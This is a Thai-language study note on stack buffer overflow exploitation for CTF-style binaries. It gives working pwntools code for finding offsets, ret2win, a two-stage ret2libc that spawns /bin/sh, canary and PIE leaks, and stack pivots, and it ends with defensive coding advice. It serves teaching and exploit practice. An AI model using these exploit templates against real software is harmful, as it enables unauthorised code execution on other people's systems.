# 03 — Stack exploitation

## รู้ได้อย่างไรว่าเป็น Stack Buffer Overflow

ตัวอย่าง root cause:

```c
void vuln(void) {
    char buf[64];
    read(0, buf, 256);              // เขียนเกิน buf
}
```

สัญญาณใน debugger:

- saved RBP/RIP มี pattern จาก input
- crash ที่ `ret`
- `cyclic_find()` ให้ offset คงที่
- stack canary error เช่น `*** stack smashing detected ***` แปลว่า overflow มีจริง แต่ canary หยุดไว้

## Workflow มาตรฐาน

### 1. หา offset

```python
from pwn import *
context.binary = elf = ELF('./chall', checksec=False)
p = process(elf.path)
p.sendline(cyclic(400, n=8))
p.wait()
core = p.corefile
offset = cyclic_find(core.read(core.rsp, 8), n=8)
print(offset)
```

บน amd64 บางครั้ง RIP ยังอยู่ที่คำสั่ง `ret` และ pattern อยู่ที่ `[rsp]` จึงควรดู stack ไม่ใช่ดู RIP อย่างเดียว

### 2. พิสูจน์ RIP control

```python
payload = flat({offset: 0x4141414242424242})
```

ตรวจใน GDB ว่า value ที่ `[rsp]` หรือ RIP ตรงกับที่ส่งจริง

### 3. เลือก payload ตาม mitigation

| เงื่อนไข | ทางเลือก |
|---|---|
| มี `win()` และ No PIE | ret2win |
| NX disabled | shellcode + jump/call stack |
| NX enabled, libc leak ได้ | ret2libc / ROP |
| gadget น้อยแต่มี `syscall` | SROP |
| dynamic binary, เขียน `.bss` ได้, ไม่มี libc leak | ret2dlresolve |
| seccomp จำกัด syscall | ORW chain |

## ret2win

```python
payload = flat(
    b'A' * offset,
    elf.symbols['win'],
)
```

ถ้า crash ใน function ที่ใช้ `movaps` ให้เพิ่ม `ret` gadget เพื่อแก้ alignment:

```python
rop = ROP(elf)
ret = rop.find_gadget(['ret']).address
payload = flat(b'A' * offset, ret, elf.symbols['win'])
```

## ret2libc แบบสอง stage

แนวคิดที่ควรจำคือ **leak → compute → call**

```python
rop = ROP(elf)
rop.call(elf.plt['puts'], [elf.got['puts']])
rop.call(elf.symbols['main'])
p.sendline(flat(b'A' * offset, rop.chain()))

leaked_puts = u64(p.recvline().strip().ljust(8, b'\0'))
libc.address = leaked_puts - libc.symbols['puts']

rop2 = ROP([elf, libc])
rop2.call(libc.symbols['system'], [next(libc.search(b'/bin/sh\0'))])
p.sendline(flat(b'A' * offset, rop2.chain()))
```

ของจริงต้องปรับการรับ output ให้ตรง protocol และตรวจว่า leak เป็น address ของ symbol ใดแน่

## Canary

Canary อยู่ก่อน saved frame/return address การ overwrite ต้องใส่ค่าเดิมกลับ:

```text
[buffer][canary][saved rbp][saved rip]
```

แหล่ง leak ที่พบบ่อย:

- format string เช่น `%15$p`
- OOB read
- unterminated string พิมพ์เลยท้าย buffer
- fork server ที่ canary ไม่เปลี่ยนระหว่าง child

อย่าคิดว่า byte แรกเป็น `\x00` แล้ว brute force ที่เหลือได้เสมอ ต้องดูจำนวน restart, fork model และ rate limit

## PIE

PIE ทำให้ symbol address ทั้ง binary เลื่อนด้วย base เดียวกัน:

```python
elf.address = leaked_main - elf.symbols['main']
```

ควรตั้ง `elf.address` ก่อนสร้าง ROP chain เพื่อให้ pwntools rebase address ถูกต้อง

## Stack pivot

ใช้เมื่อพื้นที่หลัง RIP ไม่พอ แต่เขียน payload ใหญ่ไว้ใน `.bss` หรือ heap ได้

gadget ที่พบบ่อย:

```text
leave; ret
xchg rsp, rax; ret
mov rsp, rdx; ret
```

สำหรับ `leave; ret` ต้องวาง fake RBP และ chain ให้ layout ถูก:

```text
new_stack: [next_rbp][first_gadget][...]
```

## แนวแก้โค้ด

- จำกัดจำนวน byte ด้วย `sizeof(destination)`
- ตรวจผลบวก/ลบก่อนคำนวณ remaining size
- ใช้ stack protector, PIE, NX, Full RELRO เป็น defense in depth
- อย่าเชื่อ length จาก network โดยไม่ตรวจเทียบ buffer จริง
- fuzz ด้วย ASan/UBSan เพื่อเจอ overflow เร็วขึ้น
